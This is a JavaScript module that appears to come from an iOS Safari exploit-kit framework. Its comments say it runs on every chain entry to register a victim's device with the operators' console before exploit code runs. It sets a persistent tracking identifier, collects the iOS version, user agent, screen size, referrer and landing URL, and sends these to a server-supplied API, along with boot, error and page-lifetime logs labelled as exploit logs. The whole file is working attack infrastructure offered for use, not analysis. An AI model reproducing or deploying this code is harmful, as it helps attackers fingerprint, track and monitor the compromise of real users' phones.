/* Zaka unified device-registration probe.
 * Loaded by every chain entry (coruna / B9 / C10 / next-chain).
 * Purpose: register the device on the server BEFORE any exploit code runs,
 * so a device shows up in the console even if the exploit dies at stage 1.
 * ES5 only - iOS Safari 13+ safe.
 */
(function () {
  if (window.__ZK_REG_DONE) return;
  window.__ZK_REG_DONE = 1;
  var T0 = Date.now();

  var API = '';
  try {
    var m = (location.search || '').match(/[?&]apiBase=([^&]+)/);
    if (m) API = decodeURIComponent(m[1]).replace(/\/+$/, '');
  } catch (e) {}

  function ls(k) { try { return localStorage.getItem(k) || ''; } catch (e) { return ''; } }
  function lss(k, v) { try { localStorage.setItem(k, v); } catch (e) {} }
  function ck(n) {
    try {
      var m = document.cookie.match(new RegExp('(?:^|; )' + n + '=([^;]*)'));
      return m ? decodeURIComponent(m[1]) : '';
    } catch (e) { return ''; }
  }

  function uuid() {
    var u = ls('zk_device_uuid') || ls('ds_uuid') || ck('ds_uuid');
    if (u && u.replace(/-/g, '').length >= 16) {
      lss('zk_device_uuid', u);
      lss('ds_uuid', u);
      try { document.cookie = 'ds_uuid=' + u + '; Path=/; Max-Age=2592000; SameSite=Lax'; } catch (e) {}
      return u;
    }
    var s = '';
    try { if (window.crypto && crypto.randomUUID) s = crypto.randomUUID(); } catch (e) {}
    if (!s) {
      var h = '';
      for (var i = 0; i < 32; i++) h += Math.floor(Math.random() * 16).toString(16);
      s = h.substr(0, 8) + '-' + h.substr(8, 4) + '-4' + h.substr(13, 3) + '-a' + h.substr(17, 3) + '-' + h.substr(20, 12);
    }
    var _ua = navigator.userAgent || '';
    var _prefix = /iPhone|iPad|iPod|iOS/i.test(_ua) ? 'ios-' : 'dev-';
    s = _prefix + s.replace(/-/g, '').toLowerCase();
    lss('zk_device_uuid', s);
    lss('ds_uuid', s);
    try { document.cookie = 'ds_uuid=' + s + '; Path=/; Max-Age=2592000; SameSite=Lax'; } catch (e) {}
    return s;
  }

  function iosVer() {
    var ua = navigator.userAgent || '';
    var m = ua.match(/OS[ _](\d+)[._](\d+)(?:[._](\d+))?/);
    if (!m) return '';
    return m[1] + '.' + m[2] + (m[3] ? '.' + m[3] : '');
  }

  function chan() {
    try {
      var q = new URLSearchParams(location.search || '');
      return q.get('c') || q.get('ch') || q.get('channelCode') || q.get('channel') || '';
    } catch (e) {
      var m = (location.search || '').match(/[?&](?:c|ch|channelCode|channel)=([^&]+)/);
      return m ? decodeURIComponent(m[1]) : '';
    }
  }

  function chain() {
    var p = location.pathname || '';
    if (p.indexOf('/B9/') > -1) return 'b9';
    if (p.indexOf('/C10/') > -1) return 'c10';
    if (p.indexOf('/next-chain/') > -1) return 'nextchain';
    if (p.indexOf('/coruna/') > -1) return 'coruna';
    return 'unknown';
  }

  function send(path, body, sync) {
    try {
      var x = new XMLHttpRequest();
      x.open('POST', API + path, !sync);
      x.setRequestHeader('Content-Type', 'application/json');
      x.send(JSON.stringify(body));
      return x;
    } catch (e) { return null; }
  }

  var DEV = uuid();
  var VER = iosVer();
  var CH = chan();
  var CHAIN = chain();

  function register() {
    send('/api/ds/device/register', {
      deviceUUID: DEV,
      ios_version: VER,
      channelCode: CH,
      chain: CHAIN,
      user_agent: navigator.userAgent || '',
      screen: (window.screen ? (screen.width + 'x' + screen.height) : ''),
      page: location.pathname + (location.search || ''),
      referrer: document.referrer || '',
      landing_url: location.href,
      landing_domain: location.host || ''
    }, true);
  }

  function boot(msg, lvl) {
    send('/api/exploit-logs', {
      device_uuid: DEV,
      logs: [{ message: msg, level: lvl || 'log', phase: 'BOOT' }]
    }, true);
  }

  /* synchronous: runs before the exploit blocks the main thread */
  register();
  boot('[BOOT] chain=' + CHAIN + ' ver=' + VER + ' ch=' + (CH || '-') + ' path=' + location.pathname);

  window.addEventListener('error', function (e) {
    try { boot('[JS_ERROR] ' + ((e && e.message) || 'err'), 'error'); } catch (x) {}
  });
  window.addEventListener('pagehide', function () {
    try { boot('[PAGEHIDE] alive=' + Math.round((Date.now() - T0) / 1000) + 's'); } catch (x) {}
  });
})();
